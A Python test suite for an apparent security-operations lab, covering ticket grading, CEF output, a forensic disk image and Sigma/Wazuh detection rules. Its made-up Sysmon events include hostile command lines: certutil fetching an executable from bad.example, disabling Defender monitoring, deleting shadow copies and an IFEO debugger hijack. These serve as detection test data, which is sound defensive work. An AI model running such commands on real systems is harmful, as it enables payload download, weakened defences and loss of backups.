import csv
import json
import os
import re
import tempfile
import unittest
import urllib.error
from unittest import mock

import benchmark
import cef
import evidence
import replay
import shift
import sigma


def tickets(cases, **change):
    f = tempfile.NamedTemporaryFile("w", suffix=".csv", delete=False, newline="")
    w = csv.DictWriter(f, shift.FIELDS)
    w.writeheader()
    for c in cases:
        w.writerow({"host": c.host, "verdict": c.verdict, "severity": c.severity, "escalate": c.escalate,
                    "summary": "one two three four five six seven eight", **change})
    f.close()
    return f.name


class ShiftTest(unittest.TestCase):
    def test_every_shift_is_fair(self):
        for n in range(300):
            cases = shift.build(n)
            self.assertEqual(len({c.host for c in cases}), 10, n)
            self.assertGreaterEqual(sum(c.verdict == "tp" for c in cases), 5, n)
            self.assertGreaterEqual(sum(c.verdict == "fp" for c in cases), 3, n)

    def test_same_number_gives_same_shift(self):
        self.assertEqual(shift.timeline(5), shift.timeline(5))
        self.assertNotEqual(shift.timeline(5), shift.timeline(6))

    def test_grading(self):
        cases = shift.build(1)
        self.assertEqual(shift.grade(1, tickets(cases)), 10)
        self.assertEqual(shift.grade(1, tickets(cases[:3])), 3)
        self.assertEqual(shift.grade(1, tickets(cases, summary="bad")), 0)
        self.assertEqual(shift.grade(1, tickets(cases, verdict="tp", severity="high")), sum(c.verdict == "tp" and c.severity != "low" for c in cases))


class CefTest(unittest.TestCase):
    def test_escaping_and_severity(self):
        line = cef.line({"timestamp": "2026-01-01T00:00:00.000+0000", "rule": {"id": "1", "level": 15, "description": "a|b"},
                         "data": {"src_ip": "192.0.2.1", "host": "h", "account": "u", "command": "x=1\\y"}})
        self.assertTrue(line.startswith("CEF:0|Wazuh|Wazuh|4.14|1|a\\|b|10|"))
        self.assertIn("src=192.0.2.1", line)
        self.assertIn("cs1=x\\=1\\\\y", line)


class EvidenceTest(unittest.TestCase):
    def test_answers_can_be_found_in_the_image(self):
        import subprocess
        for n in (1, 2, 3):
            t = evidence.truth(n)
            img = os.path.join(tempfile.mkdtemp(), "image.dd")
            evidence.build(n, img)
            listing = subprocess.run(["fls", "-r", "-p", img], check=True, capture_output=True, text=True).stdout
            row = next(l for l in listing.splitlines() if t["deleted_file"] in l)
            self.assertIn("*", row)
            inode = row.split("*")[1].split(":")[0].split("(")[0].strip()
            text = subprocess.run(["icat", img, inode], check=True, capture_output=True, text=True).stdout
            self.assertIn(t["access_code"], text)
            self.assertIn(t["persistence_file"][1:], listing)
            self.assertIn(t["disguised_file"][1:], listing)


def process(image, line, parent="C:\\Windows\\explorer.exe"):
    return {"Channel": "Sysmon", "EventID": "1", "Image": image, "CommandLine": line, "ParentImage": parent}


SYSTEM32 = "C:\\Windows\\System32\\"
# Rules for which the recordings under the MIT licence hold no example. These events are made up.
MADE_UP = {
    "admin_group_changed": {"Channel": "Security", "EventID": "4732", "TargetSid": "S-1-5-32-544"},
    "asrep_roasting": {"Channel": "Security", "EventID": "4768", "PreAuthType": "0", "Status": "0x0"},
    "certutil_abuse": process(SYSTEM32 + "certutil.exe", "certutil -urlcache -f http://bad.example/a a.exe"),
    "debugger_hijack": {"Channel": "Sysmon", "EventID": "13", "Details": "cmd.exe",
                        "TargetObject": "HKLM\\Image File Execution Options\\sethc.exe\\Debugger"},
    "defender_weakened": process(SYSTEM32 + "powershell.exe", "Set-MpPreference -DisableRealtimeMonitoring $true"),
    "office_shell": process(SYSTEM32 + "cmd.exe", "cmd /c x", "C:\\Office16\\WINWORD.EXE"),
    "rundll32_script": process(SYSTEM32 + "rundll32.exe", "rundll32 javascript:x"),
    "shadow_copies_deleted": process(SYSTEM32 + "vssadmin.exe", "vssadmin delete shadows /all /quiet"),
}


class DownloadTest(unittest.TestCase):
    def test_retries_when_the_server_is_busy(self):
        calls = []

        def busy_twice(url, path):
            calls.append(url)
            if len(calls) < 3:
                raise urllib.error.HTTPError(url, 503, "busy", {}, None)
            open(path, "w").close()

        with tempfile.TemporaryDirectory() as folder, mock.patch("urllib.request.urlretrieve", busy_twice), mock.patch("time.sleep"):
            benchmark.fetch("https://a.example/x", f"{folder}/x")
            self.assertEqual(os.listdir(folder), ["x"])
        self.assertEqual(len(calls), 3)


class RuleTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.rules = sigma.load()
        cls.samples = [json.loads(line) for line in replay.SAMPLES.read_text().splitlines()]

    def test_every_rule_catches_an_example(self):
        for rule in self.rules:
            events = [MADE_UP[rule.name]] if rule.name in MADE_UP else self.samples
            self.assertTrue(any(rule.matches(e) for e in events), rule.name)

    def test_no_rule_catches_everything(self):
        for rule in self.rules:
            self.assertLess(sum(rule.matches(e) for e in self.samples), len(self.samples) / 3, rule.name)

    def test_compiled_wazuh_rules_are_current(self):
        compiled = (sigma.RULES.parent / "wazuh" / "windows_rules.xml").read_text()
        self.assertEqual(compiled, sigma.to_wazuh(self.rules), "run: docker compose run --rm lab rules")
        ids = re.findall(r'rule id="(\d+)"', compiled)
        self.assertEqual(len(ids), len(set(ids)))

    def test_engine(self):
        def rule(detection, condition):
            return sigma.Rule(json.dumps({"title": "t", "level": "high", "custom": {"wazuh_id": 1}, "tags": ["attack.t1059.001"],
                                          "logsource": {"category": "process_creation"},
                                          "detection": {**detection, "condition": condition}}))
        event = process("C:\\A\\Tool.exe", "tool /X one two")
        a, b = {"Image|endswith": "\\tool.exe"}, {"CommandLine|contains|all": ["one", "two"]}
        self.assertTrue(rule({"a": a, "b": b}, "a and b").matches(event))
        self.assertFalse(rule({"a": a, "b": b}, "a and not b").matches(event))
        self.assertTrue(rule({"a": a, "b": {"Missing": "x"}}, "a and not (b)").matches(event))
        self.assertFalse(rule({"a": a}, "a").matches({**event, "EventID": "3"}))
        self.assertFalse(rule({"a": {"Image": "tool.exe"}}, "a").matches(event))        # no modifier means the whole value
        for bad in ({"a": {"Image|re": "x"}}, {"a": {"Image": "*x"}}):
            with self.assertRaises(ValueError):
                rule(bad, "a")
        with self.assertRaises(ValueError):
            rule({"a": a}, "a and c")
        with self.assertRaises(ValueError):
            rule({"a": a}, "a b")

if __name__ == "__main__":
    unittest.main()
